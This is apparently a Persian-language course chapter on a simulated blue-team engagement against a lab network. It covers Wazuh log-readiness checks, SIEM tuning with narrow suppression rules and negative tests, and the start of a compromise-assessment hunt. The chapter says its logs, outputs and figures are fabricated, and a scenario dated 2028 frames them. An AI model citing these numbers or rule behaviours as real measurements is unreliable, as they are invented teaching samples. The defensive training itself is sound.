# PRO-02 : Capstone engagement

**موضوع :** اجرای یک engagement کامل روی لابراتوار، دقیقاً مثل یک مشتری واقعی.

**نسخه‌های مبنا :** ‏Wazuh 4.14.11، ‏Security Onion 2.4.211، ‏Sysmon 15.21 (schema 4.91)، ‏Windows 11 24H2 و Windows Server 2022، ‏Velociraptor 0.77.4، ‏ATT&CK v20.1.

**جست‌وجوی وب :** در تاریخ 2026-12-15 انجام شد، فقط برای مستندات رسمی و نسخه‌ها. فهرست در بخش 10.3 است.

**نمونه‌ها ساختگی‌اند :** همه‌ی لاگ‌ها، خروجی‌ها، عددها و یافته‌های این فصل برای آموزش ساخته شده‌اند و از اجرای واقعی نیستند.

**اسکریپت‌ها اجرا نشده‌اند :** هیچ‌کدام از اسکریپت‌ها و ruleهای این فصل توسط نویسنده اجرا نشده است. قبل از هر استفاده در لابراتوار خودت تستشان کن.

**زمان :** همه‌ی زمان‌ها UTC است. تهران UTC+03:30 است.

**تاریخ‌های engagement :** از 2028-01-22 تا 2028-02-08. این بازه بعد از همه‌ی رخدادهای فصل‌های قبل است (آخرین تاریخ L3-10 در ژانویه‌ی 2028 است).

**پیش‌نیاز :** همه‌ی فصل‌های BASE تا L3 و PRO-01. این فصل چیز تازه‌ای نصب نمی‌کند، فقط چیزهای قبلی را کنار هم می‌گذارد.

**فایل‌های این فصل (همه در پوشه‌ی `PRO-02/`) :**

| فایل | کار |
|---|---|
| `PRO-02-capstone-engagement.md` | همین فصل |
| `PRO-02-final-report-CORP-2028-01.md` | گزارش نهایی مشتری (تحویل‌دادنی اصلی) |
| `PRO-02-engagement-plan.md` | برنامه‌ی engagement، ‏RACI، معیارهای پذیرش و برگه‌ی امتیازدهی |
| `PRO-02-Get-HostLogReadiness.ps1` | بررسی فقط‌خواندنی آمادگی لاگ روی هر host ویندوزی |
| `PRO-02-log-readiness-check.py` | ماتریس آمادگی لاگ از روی indexer |
| `PRO-02-readiness-matrix-lab.csv` | ورودی ماتریس برای لابراتوار |
| `PRO-02-alert-noise-report.py` | گزارش noise قبل و بعد از tuning |
| `PRO-02-suppression-register.csv` | دفتر suppressionها با تاریخ انقضا |
| `PRO-02-wazuh-rules.xml` | ‏ruleهای 109200 تا 109221 |
| `PRO-02-agent-conf-additions.xml` | ‏FIM روی فایل‌های Velociraptor (کنترل جبرانی) |
| `PRO-02-Invoke-IncidentSimulation.ps1` | شبیه‌سازی trace-only رخداد چندمرحله‌ای |

---

## 1. هدف فصل

در این فصل یک engagement کامل را از kickoff تا تحویل گزارش روی لابراتوار اجرا می‌کنی.
مشتری همان corp.internal است و تو هم مشاور هستی و هم (با کلاه دیگر) مالک لابراتوار در نقش مشتری.
شش فاز داری: kickoff، سنجش آمادگی لاگ، tuning، ‏compromise assessment، رخداد شبیه‌سازی‌شده و گزارش نهایی.
هر فاز تحویل‌دادنی و معیار پذیرش دارد، چون در پروژه‌ی واقعی پول بر اساس همین‌ها پرداخت می‌شود.
خروجی نهایی یک گزارش مشتری با executive summary است که در فایل جدا تحویل می‌شود.

**فرض‌های این فصل (چون اجرا بدون پرسش بود) :**

- وضعیت لابراتوار همان وضعیت بعد از INC-2027-012 است که در L3-10 بخش 3.1 آمده.
- شناسه‌ها: engagement ‏`CORP-2028-01`، قرارداد `SOW-2028-01`، مجوز `AUTH-2028-01`، پیوست شبیه‌سازی `AUTH-2028-01-A1`، رخداد شبیه‌سازی‌شده `SIM-2028-001`.
- مشاور فقط دسترسی خواندن دارد. هر تغییر روی سیستم مشتری را ادمین مشتری اجرا می‌کند.
- هفته‌ی کاری مشتری شنبه تا چهارشنبه است (همان پروفایل شرکت 60 نفره‌ی فصل‌های قبل).
- مسیر 10.10.10.0/24 به sink روی Kali ‏(10.10.99.5) همان‌طور که در L2-05 بود باز است.

---

## 2. مفاهیم

### 2.1 engagement یعنی زنجیره‌ی تعهد، نه زنجیره‌ی ابزار

- در فصل‌های قبل هر مهارت را جدا تمرین کردی.
- مشتری مهارت نمی‌خرد، نتیجه‌ی قابل‌پذیرش می‌خرد.
- هر فاز یک «تحویل‌دادنی» دارد و یک «معیار پذیرش» که بله یا نه جواب می‌دهد.
- معیار پذیرشِ مبهم یعنی دعوای آخر پروژه.
- ترتیب فازها دلیل دارد: بدون لاگ آماده، tuning بی‌معنی است. بدون tuning، ‏hunt زیر noise گم می‌شود. بدون هر دو، رخداد را نمی‌بینی.

```mermaid
flowchart LR
    P0[P0 Kickoff<br/>مجوز و دسترسی] --> P1[P1 Log readiness<br/>چه داده‌ای داریم]
    P1 --> P2[P2 SIEM tuning<br/>صف قابل‌کار]
    P2 --> P3[P3 Compromise assessment<br/>الان کسی داخل است؟]
    P3 --> P4[P4 رخداد شبیه‌سازی‌شده<br/>آیا می‌بینیم و جمع می‌کنیم؟]
    P4 --> P5[P5 گزارش و بستن]
    P1 -. محدوده‌ی دید .-> P3
    P1 -. محدودیت‌ها .-> P5
    P4 -. gap تازه .-> P2
```

### 2.2 سه لایه‌ی آمادگی لاگ

- لایه‌ی 1 : لاگ روی host تولید می‌شود (audit policy، ‏Sysmon، اندازه‌ی log).
- لایه‌ی 2 : ‏agent آن را جمع می‌کند و می‌فرستد.
- لایه‌ی 3 : در index دیده می‌شود و قابل جست‌وجو است.
- هر لایه جدا خراب می‌شود و هر کدام ابزار بررسی خودش را دارد.
- «جدول شروع telemetry» می‌گوید هر host از چه تاریخی داده دارد. بدون آن جمله‌ی «چیزی پیدا نشد» ارزش ندارد.

### 2.3 فرق alerts و archives

- ‏`wazuh-alerts-*` فقط eventهایی را دارد که یک rule با level ≥ 3 رویشان نشسته (‏`log_alert_level` برابر 3).
- ‏`wazuh-archives-*` همه‌ی eventها را دارد، اگر `logall_json` روشن باشد (در L3-01 روشن شد).
- نگهداری لابراتوار: alerts ‏30 روز hot و حذف در 90 روز. ‏archives فقط 21 روز.
- پس «در alerts نیست» یعنی «rule ندارد»، نه «لاگ نمی‌آید».
- و «تا کجا عقب می‌توانم بروم» برای هر نوع داده فرق دارد.

### 2.4 tuning یعنی کم‌کردن کار، نه کم‌کردن دید

- صف Tier 1 از L3-02 : ‏`rule.level >= 7 AND NOT rule.groups:l302_suppressed`.
- ‏suppression با یک child rule باریک در level 3 انجام می‌شود، نه level 0 و نه whitelist روی IP یا account.
- هر suppression صاحب، شماره‌ی change و تاریخ بازبینی دارد.
- بعد از tuning، ‏ruleی که صفر شده دو معنی دارد: درست tune شده یا خراب شده. باید ثابت کنی کدام.

### 2.5 compromise assessment چه چیزی را ثابت نمی‌کند

- سؤال فاز: «در داده‌ای که داریم، در این بازه، نشانه‌ی نفوذ فعال هست؟»
- جواب درست همیشه سه قید دارد: کدام hostها، کدام بازه، کدام تکنیک‌ها.
- «نبودِ شاهد» فقط وقتی ارزش دارد که نشان بدهی اگر بود می‌دیدی (coverage test از L3-01).

### 2.6 شبیه‌سازی trace-only

- هدف تولید telemetry است، نه نفوذ.
- هر مرحله فقط با دستورهای داخلی ویندوز اجرا می‌شود و یک marker دارد.
- قاعده‌ی PRO-01 : ‏marker فقط برچسب می‌زند. هیچ ruleی را ساکت نمی‌کند.
- یک فایل ground truth همه‌ی مرحله‌ها را ثبت می‌کند. تحلیلگر تا زمان امتیازدهی آن را نمی‌بیند.
- سرقت credential شبیه‌سازی نمی‌شود. دلیل: برای سنجش دید مدافع لازم نیست و خطر واقعی دارد.

---

## 3. فازهای engagement

تقویم کلی (2028-01-01 شنبه است):

```mermaid
gantt
    dateFormat YYYY-MM-DD
    axisFormat %m-%d
    title CORP-2028-01
    section فازها
    P0 Kickoff                 :p0, 2028-01-22, 1d
    P1 Log readiness           :p1, 2028-01-23, 3d
    P2 Tuning (deploy 01-26)   :p2, 2028-01-25, 7d
    P3 Compromise assessment   :p3, 2028-01-29, 3d
    P4 رخداد شبیه‌سازی‌شده       :p4, 2028-02-01, 2d
    P5 گزارش و بستن            :p5, 2028-02-05, 4d
```

| فاز | سرویس PRO-01 | تاریخ | تحویل‌دادنی اصلی |
|---|---|---|---|
| P0 | – | 2028-01-22 | صورت‌جلسه‌ی kickoff، مجوز امضاشده |
| P1 | S1 | 2028-01-23 تا 01-25 | ماتریس آمادگی و جدول شروع telemetry |
| P2 | S5 | 2028-01-25 تا 02-01 | گزارش noise قبل و بعد، دفتر suppression |
| P3 | S6 | 2028-01-29 تا 01-31 | پنج hunt record و نتیجه‌ی assessment |
| P4 | S4 | 2028-02-01 تا 02-02 | ‏timeline، برگه‌ی امتیاز، ‏rule تازه |
| P5 | همه | 2028-02-05 تا 02-08 | گزارش نهایی، گواهی بستن دسترسی |

جزئیات RACI و برگه‌ی امتیاز در `PRO-02-engagement-plan.md` است.

### 3.0 فاز P0 : Kickoff ‏(2028-01-22)

**چه می‌کنی :**

- جلسه‌ی 60 دقیقه‌ای با تصمیم‌گیر (مدیرعامل)، ‏h.ahmadi (رابط فنی) و b.tehrani ‏(SOC).
- مرور SOW-2028-01 خط به خط: scope، خارج از scope، تحویل‌دادنی‌ها، معیار پذیرش.
- امضای AUTH-2028-01 ‏(اعتبار 2028-01-22 تا 2028-02-08) و پیوست A1 برای شبیه‌سازی.
- قالب همه‌ی این سندها از PRO-01 است. این فصل فقط مقدارها را پر می‌کند.

**دسترسی‌هایی که می‌گیری :**

| دسترسی | نام | سطح | انقضا |
|---|---|---|---|
| AD | `CORP\ext.consultant` | ‏Domain Users، بدون عضویت اضافه | 2028-02-08 |
| ‏Wazuh indexer و dashboard | `pro02_ro` | فقط‌خواندنی روی alerts و archives | حذف در 2028-02-08 |
| ‏SRV-LNX01 | کاربر ssh مشاور | بدون sudo، محل اجرای اسکریپت‌های Python | 2028-02-08 |
| اجرای اسکریپت روی hostها | – | توسط `CORP\hd.ops` و `CORP\t0.n.amini` | – |

- چرا مشاور admin نمی‌گیرد: اگر در فاز P3 چیزی پیدا شود، نباید خودت یکی از مظنون‌ها باشی.
- **داده‌ی حساس :** از همین لحظه لاگ‌های مشتری در دست توست. قواعد NDA و data handling فصل PRO-01 فعال است.

**قواعد deconfliction :**

- هر فعالیت مشاور marker دارد: ‏`PRO02-ENG-CORP-2028-01-<host>-<UTC>` یا `PRO02-SIM-CORP-2028-01-<stage>-<UTC>`.
- ‏SOC مشتری alert برچسب‌دار را هم triage می‌کند. فقط بعد از تطبیق با marker و پنجره‌ی زمانی می‌بندد.
- اگر در هر فاز نشانه‌ی مهاجم واقعی دیدی: توقف کار، تماس تلفنی با b.tehrani در 30 دقیقه، هیچ پاک‌سازی‌ای بدون تصمیم مشتری.
- این «بند کشف نفوذ فعال» باید قبل از شروع امضا شده باشد، نه وسط بحران.

**تحویل‌دادنی‌ها :**

- صورت‌جلسه‌ی kickoff با تصمیم‌ها و نام صاحب هر اقدام.
- ‏AUTH-2028-01 و A1 امضاشده.
- فهرست دسترسی‌ها با تاریخ انقضا.
- برنامه‌ی ارتباط: گزارش وضعیت کوتاه هر روز کاری ساعت 12:30 UTC ‏(16:00 تهران).

**معیار پذیرش :**

- مجوز امضاشده قبل از اولین query وجود دارد.
- با `pro02_ro` یک `_count` روی هر دو index جواب می‌دهد و هیچ درخواست نوشتن قبول نمی‌شود.
- شماره‌ی تماس اضطراری دو طرف تست شده است (یک تماس واقعی، نه فقط نوشتن شماره).

**تست دسترسی** (روی SRV-LNX01، با کاربر مشاور):

```bash
# خواندن باید جواب بدهد:
curl -sk -u pro02_ro "https://10.10.10.50:9200/wazuh-archives-*/_count?q=agent.name:DC01"
# نوشتن باید 403 بدهد:
curl -sk -u pro02_ro -X POST "https://10.10.10.50:9200/wazuh-alerts-pro02test/_doc" -H 'Content-Type: application/json' -d '{"t":1}'
```

- پارامتر `-u pro02_ro` رمز را می‌پرسد و در history نمی‌ماند.
- تأیید: دستور اول یک `count` عددی می‌دهد. دستور دوم `security_exception` با status ‏403 می‌دهد.
- اگر دستور دوم 201 داد، دسترسی فقط‌خواندنی نیست. کار را شروع نکن و به h.ahmadi بگو.

### 3.1 فاز P1 : Log readiness assessment ‏(2028-01-23 تا 01-25)

**سؤال فاز :** برای هر سؤال تحقیقی مهم، داده‌اش هست، تازه است و تا چه تاریخی عقب می‌رود؟

**گام 1 : لایه‌ی host** (اجرا توسط ادمین مشتری، روی هر host ویندوزی)

```powershell
# روی WS01 و WS02 با CORP\hd.ops، PowerShell elevated:
.\PRO-02-Get-HostLogReadiness.ps1 -Role Workstation -OutFile C:\ProgramData\PRO-02\readiness-WS01.csv
# روی DC01 با CORP\t0.n.amini:
.\PRO-02-Get-HostLogReadiness.ps1 -Role DC -OutFile C:\ProgramData\PRO-02\readiness-DC01.csv
# روی EX01:
.\PRO-02-Get-HostLogReadiness.ps1 -Role Server -OutFile C:\ProgramData\PRO-02\readiness-EX01.csv
```

- اسکریپت فقط می‌خواند. تنها نوشتنش همان فایل `-OutFile` است و این در RoE آمده.
- پارامتر `-Role` فهرست subcategoryهای مورد انتظار audit را عوض می‌کند.
- تأیید: exit code صفر یعنی بدون GAP، یک یعنی GAP دارد، دو یعنی خطای اجرا.
- روی SRV-LNX01 اسکریپت نداریم. همان بررسی‌های BASE-02 را دستی بزن: ‏`systemctl is-active auditd wazuh-agent` و `auditctl -l | wc -l`.

خلاصه‌ی خروجی EX01 ‏(2028-01-23T08:40Z، فقط ردیف‌های مهم):

| Area | Check | Value | Expected | Status |
|---|---|---|---|---|
| audit | Process Creation | Success | Success | OK |
| audit | Security System Extension | Success | Success | OK |
| registry | ProcessCreationIncludeCmdLine_Enabled | 1 | 1 | OK |
| registry | EnableScriptBlockLogging | not set | 1 | GAP |
| eventlog | Security | max 20 MB, oldest 2028-01-21 | enabled, max >= 1024 MB | GAP |
| sysmon | service Sysmon64 | Running | Running | OK |
| agent | service WazuhSvc | Running | Running | OK |
| time | offset to DC01.corp.internal | 0.0131 s | abs < 2 s | OK |
| ad | computer object parent | OU=Servers | an OU with the audit and Sysmon GPOs linked | OK |

خواندن ردیف به ردیف:

- ‏`EnableScriptBlockLogging = not set` : روی EX01 هیچ 4104 تولید نمی‌شود. یعنی PowerShell روی mail server کور است.
- ‏Security با 20 MB : قدیمی‌ترین رکورد دو روز پیش است. اگر agent دو روز قطع شود، آن بازه برای همیشه رفته است.
- ‏`Security System Extension = Success` : شرط دیدن 4697 است. در فاز P4 به آن نیاز داری.
- ردیف agent فقط می‌گوید سرویس بالا است. نمی‌گوید داده می‌رسد. آن را گام 2 می‌گوید.

**گام 2 : لایه‌ی index** (روی SRV-LNX01، کاربر مشاور)

```bash
export WAZUH_INDEXER_URL=https://10.10.10.50:9200 WAZUH_INDEXER_USER=pro02_ro
read -rs WAZUH_INDEXER_PASS && export WAZUH_INDEXER_PASS
python3 PRO-02-log-readiness-check.py --matrix PRO-02-readiness-matrix-lab.csv \
  --index 'wazuh-archives-*' --window-days 21 --stale-hours 24 --insecure \
  --markdown readiness-archives-20280123.md
```

- پارامتر `--index` : اول archives، چون سؤال «داده می‌رسد؟» است. بعد یک بار هم با alerts.
- پارامتر `--window-days 21` : برابر نگهداری archives. بیشتر از آن عدد دروغ می‌دهد.
- پارامتر `--stale-hours 24` : اگر آخرین event از 24 ساعت قدیمی‌تر باشد STALE می‌شود.
- پارامتر `--insecure` فقط برای گواهی self-signed لابراتوار است.
- تأیید: خط آخر `Required rows OK: x/y` را می‌دهد و exit code یک یعنی gap هست.

خروجی (کوتاه‌شده):

```text
PRO-02 log readiness  index wazuh-archives-*  window 21 d  stale 24 h  now 2028-01-23T09:10:22Z
host       data type              state       hits  first in window   last              req
DC01       security               OK        412906  2028-01-02 09:10  2028-01-23 09:10  yes
DC01       kerberos-4769          OK         38114  2028-01-02 09:11  2028-01-23 09:09  yes
DC01       sysmon-process         OK         51720  2028-01-02 09:10  2028-01-23 09:10  yes
EX01       security               OK        120338  2028-01-02 09:10  2028-01-23 09:10  yes
EX01       powershell-4104        MISSING        0  -                 -                 yes
WS01       sysmon-process         OK         64402  2028-01-02 09:12  2028-01-23 09:09  yes
WS02       sysmon-network         OK         18877  2028-01-02 09:14  2028-01-23 09:08  yes
SRV-LNX01  auditd                 OK         90211  2028-01-02 09:10  2028-01-23 09:10  yes
FW01       filterlog              OK        204560  2028-01-02 09:10  2028-01-23 09:10  yes
MikroTik   router-syslog          STALE       7312  2028-01-02 09:11  2028-01-20 14:02  yes

Required rows OK: 21/23 = 91.3 %
Gaps to explain in the readiness report: EX01/powershell-4104, MikroTik/router-syslog
```

خواندن ستون‌ها:

- ‏`state` : ‏OK، ‏STALE (داده بوده ولی قطع شده) یا MISSING (در کل پنجره هیچ).
- ‏`first in window` : اگر برابر شروع پنجره است، یعنی داده از قبل هم بوده و سقف را retention گذاشته، نه host.
- ‏`last` برای MikroTik : ‏2028-01-20 14:02. سه روز است syslog نیامده و کسی نفهمیده.
- ‏`req` : ردیف‌های `no` در درصد نمی‌آیند ولی در گزارش می‌آیند.

همان دستور با `--index 'wazuh-alerts-*' --window-days 30` یک فرق مهم نشان می‌دهد:

```text
DC01       kerberos-4769          MISSING        0  -                 -                 yes
```

- ‏4769 می‌رسد (در archives هست) ولی هیچ ruleی با level ≥ 3 رویش نمی‌نشیند.
- نتیجه: برای Kerberoasting فقط 21 روز عقب می‌توانی بروی، نه 90 روز.
- این رفتار به ruleset بستگی دارد. در لابراتوار خودت همین مقایسه را بزن و به عدد این فصل تکیه نکن.

**گام 3 : جدول شروع telemetry**

| Host | Agent | شروع داده‌ی قابل‌اتکا | دلیل |
|---|---|---|---|
| DC01 | 001 | 2027-09-01 | بازگردانی از backup در INC-2027-012 |
| EX01 | 005 | ‏Security از قبل، ‏Sysmon از 2027-10-18 | CHG-2027-079 |
| WS01 | 013 | 2027-09-18 | rebuild، ‏agent تازه |
| WS02 | 014 | 2027-09-18 | rebuild، ‏agent تازه |
| SRV-LNX01 | 003 | بدون وقفه‌ی ثبت‌شده | – |
| همه (archives) | – | 2028-01-02 در روز اجرا | نگهداری 21 روز |

- هر جمله‌ی گزارش که می‌گوید «پیدا نشد» باید به این جدول ارجاع بدهد.

**یافته‌های فاز :**

| شناسه | یافته | اثر | اقدام و صاحب |
|---|---|---|---|
| F-R1 | روی EX01 ‏Script Block Logging خاموش است | ‏PowerShell روی mail server دیده نمی‌شود | لینک GPO، ‏t0.n.amini، انجام 2028-01-25 |
| F-R2 | ‏Security log روی EX01 فقط 20 MB است | نگهداری محلی حدود 2 روز | افزایش به 1 GB، ‏h.ahmadi، باز |
| F-R3 | ‏syslog میکروتیک از 2028-01-20T14:02Z قطع است | عبور بین LAN و 10.10.99.0/24 دیده نمی‌شود | ‏logging rule غیرفعال بود، ‏h.ahmadi در 2028-01-25 فعال کرد |
| F-R4 | ‏4769 فقط در archives است | ‏lookback برای Kerberos فقط 21 روز | تصمیم مشتری: ‏rule سطح 3 یا قبول ریسک |
| F-R5 | ‏EX01 بدون Velociraptor است | ‏hunt روی EX01 دستی و محدود | ‏backlog مشتری |
| F-R6 | هیچ هشداری برای «منبع ساکت» وجود ندارد | قطعی سه‌روزه‌ی F-R3 کشف نشد | توصیه‌ی R-03 در گزارش |

- درباره‌ی F-R3 : چه کسی rule را غیرفعال کرد **نامعلوم** است. لاگ خود روتر نگه داشته نشده بود.
- بازه‌ی 2028-01-20T14:02Z تا 2028-01-25T10:15Z برای لاگ روتر کور می‌ماند و در محدودیت‌های گزارش می‌آید.

**تحویل‌دادنی‌ها :**

- ماتریس آمادگی (دو نسخه: archives و alerts).
- خروجی اسکریپت host برای چهار host ویندوزی.
- جدول شروع telemetry.
- فهرست یافته‌ها با صاحب و تاریخ.

**معیار پذیرش :**

- حداقل 95٪ ردیف‌های required در archives ‏OK باشد، یا هر gap باقی‌مانده با امضای مشتری «پذیرفته» شود.
- اجرای دوباره در 2028-01-25T11:00Z : ‏`Required rows OK: 23/23 = 100.0 %`.
- ‏F-R2، ‏F-R4 و F-R5 با تصمیم کتبی h.ahmadi به backlog رفتند. این هم پذیرش است، چون تصمیم با مشتری است نه با تو.

### 3.2 فاز P2 : SIEM tuning ‏(2028-01-25 تا 02-01)

**سؤال فاز :** صف Tier 1 چقدر کار بی‌فایده دارد و چطور بدون کورشدن کمش کنیم؟

**گام 1 : baseline**

```bash
python3 PRO-02-alert-noise-report.py --from 2028-01-19T08:00:00Z --to 2028-01-25T00:00:00Z \
  --top 15 --queue-level 7 --exclude 'rule.groups:l302_suppressed' --insecure \
  --markdown noise-baseline.md
```

- پنجره 136 ساعت است: چهارشنبه 08:00 تا پایان دوشنبه.
- پارامتر `--queue-level 7` و `--exclude` همان تعریف صف L3-02 را می‌سازند.
- تأیید: جمع ستون count باید با عدد «queue alerts» بالای گزارش برابر باشد.

خلاصه‌ی خروجی baseline (صف Tier 1):

| Rule | Level | Count | سهم | تجمعی | Agents | منبع |
|---|---|---|---|---|---|---|
| 101705 | 10 | 1,932 | 63.2٪ | 63.2٪ | 3 | L1-07، ‏encoded PowerShell |
| 101724 | 8 | 868 | 28.4٪ | 91.5٪ | 4 | L1-07، ‏4697 |
| 103134 | 10 | 41 | 1.3٪ | 92.9٪ | 3 | L3-01، ‏discovery burst |
| 101725 | 12 | 6 | 0.2٪ | 93.1٪ | 2 | L1-07، ‏task |
| سایر (19 rule) | 7 تا 13 | 212 | 6.9٪ | 100٪ | – | – |
| **جمع** | – | **3,059** | – | – | – | حدود 540 در روز |

- دو rule بیش از 91٪ صف را می‌سازند. tuning همیشه از بالای همین جدول شروع می‌شود.

**گام 2 : مورد T-1 ‏(rule 101705)**

یک alert نمونه از baseline:

```json
{"timestamp":"2028-01-22T06:30:04.412+0000",
 "rule":{"id":"101705","level":10,"description":"L1-07: encoded PowerShell command on WS01.corp.internal, parent C:\\Program Files\\Velociraptor\\Velociraptor.exe, user NT AUTHORITY\\SYSTEM"},
 "agent":{"id":"013","name":"WS01","ip":"10.10.10.21"},
 "data":{"win":{"system":{"eventID":"1","computer":"WS01.corp.internal"},
  "eventdata":{"image":"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
   "originalFileName":"PowerShell.EXE",
   "commandLine":"\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" -ExecutionPolicy Unrestricted -encodedCommand JABQAHIAbwBnAHIAZQBzAHMAUAByAGUAZgBlAHIAZQBuAGMAZQA9ACcAUwBpAGwAZQBuAHQAbAB5AEMAbwBuAHQAaQBuAHUAZQAnAA==",
   "parentImage":"C:\\Program Files\\Velociraptor\\Velociraptor.exe",
   "user":"NT AUTHORITY\\SYSTEM","processId":"7716","parentProcessId":"3104"}}}}
```

- ‏`parentImage` : ‏client خود Velociraptor ‏(L3-04). ‏huntهای زمان‌بندی‌شده artifactهای PowerShell اجرا می‌کنند.
- ‏`user` : ‏SYSTEM، چون سرویس Velociraptor با SYSTEM بالا می‌آید.
- ‏`commandLine` : رشته‌ی base64 را decode کن. همیشه. این نمونه می‌شود `$ProgressPreference='SilentlyContinue'`.
- شکل دقیق command line در Velociraptor را نویسنده تأیید نکرده است (بخش 10.4). الگو را از archives خودت بردار.

تصمیم tuning :

- راه غلط: ‏whitelist روی `agent.name` یا روی کل SYSTEM. هر دو یک مخفیگاه بزرگ می‌سازند.
- راه درست: ‏child rule ‏109210 با سه شرط هم‌زمان: ‏`parentImage` دقیق، ‏`user` برابر SYSTEM و شکل command line.
- ‏level آن 3 و گروهش `l302_suppressed` است. پس در alerts می‌ماند ولی از صف بیرون می‌رود.
- کنترل جبرانی: ‏rule ‏109211 با level 12 روی تغییر `Velociraptor.exe` و `client.config.yaml` ‏(FIM از `PRO-02-agent-conf-additions.xml`).
- بدون 109211، هر کس فایل Velociraptor را عوض کند زیر suppression تو پنهان می‌شود.

**گام 3 : مورد T-2 ‏(rule 101724)**

```json
{"timestamp":"2028-01-21T03:14:55.108+0000",
 "rule":{"id":"101724","level":8},
 "agent":{"id":"014","name":"WS02","ip":"10.10.10.22"},
 "data":{"win":{"system":{"eventID":"4697","channel":"Security","computer":"WS02.corp.internal"},
  "eventdata":{"subjectUserName":"WS02$","subjectUserSid":"S-1-5-18",
   "serviceName":"MpKslA91C03F2",
   "serviceFileName":"C:\\ProgramData\\Microsoft\\Windows Defender\\Definition Updates\\{5E0B1C6A-3F52-4C1E-9B7D-2A64D0E8F113}\\MpKslDrv.sys",
   "serviceType":"0x1","serviceStartType":"3","serviceAccount":""}}}}
```

- ‏`serviceName` : ‏`MpKsl` به‌علاوه‌ی 8 رقم hex. ‏Defender در هر به‌روزرسانی definition یک driver موقت نصب می‌کند.
- ‏`serviceType 0x1` : ‏kernel driver. همین باعث می‌شود نتوانی سرسری ردش کنی.
- ‏`serviceFileName` : مسیر زیر `Definition Updates\{GUID}`. این پوشه فقط برای SYSTEM و TrustedInstaller نوشتنی است.
- ‏child rule ‏109213 هر دو را با هم می‌خواهد: شکل نام و مسیر کامل فایل.
- فقط نام کافی نیست. مهاجم می‌تواند سرویسش را `MpKsl12345678` بنامد.
- پیشوند مسیر (‏`\??\`) در بعضی نسخه‌ها می‌آید. ‏regex هر دو شکل را قبول می‌کند ولی تست نشده است.

**گام 4 : مورد T-3، ‏suppressionهای منقضی**

- در repo مشتری (‏`/srv/git/detections.git` و فایل‌های Suricata) دنبال هر چیزی بگرد که چیزی را ساکت می‌کند.
- نتیجه در `PRO-02-suppression-register.csv` است: پنج مورد قدیمی، همه از تاریخ بازبینی گذشته.

| شناسه | چیز | فصل | انقضا | وضعیت در 2028-01-24 | تصمیم مشتری |
|---|---|---|---|---|---|
| SUP-01 | rule 101800 | L1-08 | 2027-03-18 | 312 روز گذشته | حذف |
| SUP-02 | rule 103250 | L3-02 | 2027-07-14 | 194 روز گذشته | تمدید بعد از backtest |
| SUP-03 | suppress SID 1130023 | L1-05 | 2027-03-13 | 317 روز گذشته | حذف |
| SUP-04 | threshold SID 1130020 | L1-05 | 2027-01-13 | 376 روز گذشته | تمدید |
| SUP-05 | allowlist 198.51.100.23/32 | L1-06 | 2027-03-16 | 314 روز گذشته | حذف، صاحب پیدا نشد |

- تو فهرست می‌کنی و پیشنهاد می‌دهی. تمدید یا حذف را مشتری تصمیم می‌گیرد.
- ‏suppression بدون صاحب را هیچ‌وقت خودت «چون بی‌خطر به نظر می‌رسد» نگه ندار.

**گام 5 : deploy با change request**

- ‏CR-CORP-2028-01-02 ‏(قالب PRO-01) : اضافه‌شدن `PRO-02-wazuh-rules.xml` و بلوک agent.conf، حذف SUP-01 و SUP-03 و SUP-05.
- مسیر: ‏branch در repo، ‏`L3-02-ci.sh`، تأیید b.tehrani، ‏deploy با `detdeploy` در 2028-01-26T08:00Z.
- ‏rollback : ‏revert همان commit و restart manager. زمان تخمینی 10 دقیقه.

تست قبل از merge (روی wazuh، توسط b.tehrani):

```bash
python3 L3-02-run-tests.py logtest          # همه‌ی تست‌های قبلی باید سبز بمانند
/var/ossec/bin/wazuh-logtest                # نمونه‌ی T-1 را paste کن
```

- تأیید: برای نمونه‌ی T-1 باید `id: '109210'` و `level: '3'` ببینی.
- تست منفی واجب است: همان نمونه با `parentImage` برابر `C:\Users\Public\Velociraptor.exe` باید 101705 بدهد، نه 109210.
- تست منفی دوم: نمونه‌ی T-2 با `serviceFileName` برابر `C:\Users\Public\MpKslDrv.sys` باید 101724 بماند.

**گام 6 : اندازه‌گیری بعد**

```bash
python3 PRO-02-alert-noise-report.py --from 2028-01-19T08:00:00Z --to 2028-01-25T00:00:00Z \
  --compare-from 2028-01-26T08:00:00Z --compare-to 2028-02-01T00:00:00Z \
  --queue-level 7 --exclude 'rule.groups:l302_suppressed' --insecure --markdown noise-compare.md
```

- دو پنجره هم‌طول‌اند و همان روزهای هفته را دارند. بدون این، مقایسه بی‌ارزش است.
- پنجره‌ی دوم قبل از شبیه‌سازی 2028-02-01 تمام می‌شود تا عددها آلوده نشوند.

| Rule | قبل | بعد | توضیح |
|---|---|---|---|
| 101705 | 1,932 | 4 | 1,918 مورد به 109210 رفت |
| 101724 | 868 | 9 | 861 مورد به 109213 رفت |
| 103134 | 41 | 38 | دست‌نخورده |
| 101725 | 6 | 5 | دست‌نخورده |
| سایر | 212 | 203 | دست‌نخورده |
| **صف Tier 1** | **3,059** | **259** | کاهش 91.5٪، از حدود 540 به حدود 46 در روز |

- چهار 101705 باقی‌مانده واقعاً باید دیده شوند. در فاز P3 بررسی می‌شوند (CA-H04).
- گزارش یک بخش دیگر هم دارد: ‏ruleهایی که بعد از tuning صفر شده‌اند.
- در این اجرا rule ‏102611 از 3 به 0 رسید. ‏tuning به آن دست نزده بود.
- بررسی: سه alert قبلی از تست b.tehrani در 2028-01-20 بود. تست logtest آن rule هنوز سبز است. پس «خراب» نیست، «بدون رخداد» است.
- ‏rule ‏102614 در 90 روز هیچ alertی نداشته و تست هم ندارد. این «خراب است» نیست، «نامعلوم» است و به backlog می‌رود.

**تحویل‌دادنی‌ها :**

- گزارش noise قبل و بعد.
- ‏CR-CORP-2028-01-02 با نتیجه‌ی تست‌های مثبت و منفی.
- دفتر suppression با هفت ردیف و تاریخ بازبینی 2028-07-26 برای موردهای زنده.

**معیار پذیرش :**

- صف Tier 1 حداقل 50٪ کم شود، در پنجره‌ی هم‌طول و هم‌روز.
- هیچ rule با level ≥ 7 حذف یا level 0 نشده باشد.
- هر suppression تازه تست منفی، صاحب و تاریخ بازبینی داشته باشد.
- شبیه‌سازی فاز P4 بعد از tuning هنوز دیده شود. این آزمون واقعی است و جوابش در 3.4 می‌آید.

### 3.3 فاز P3 : Compromise assessment hunt ‏(2028-01-29 تا 01-31)

**سؤال فاز :** در داده‌ی موجود، نشانه‌ی نفوذ فعال یا گذشته هست؟

**قاب کار :**

- قالب هر hunt همان hunt record فصل L3-01 است: فرضیه به شکل ABLE، ‏coverage test، نتیجه و confidence.
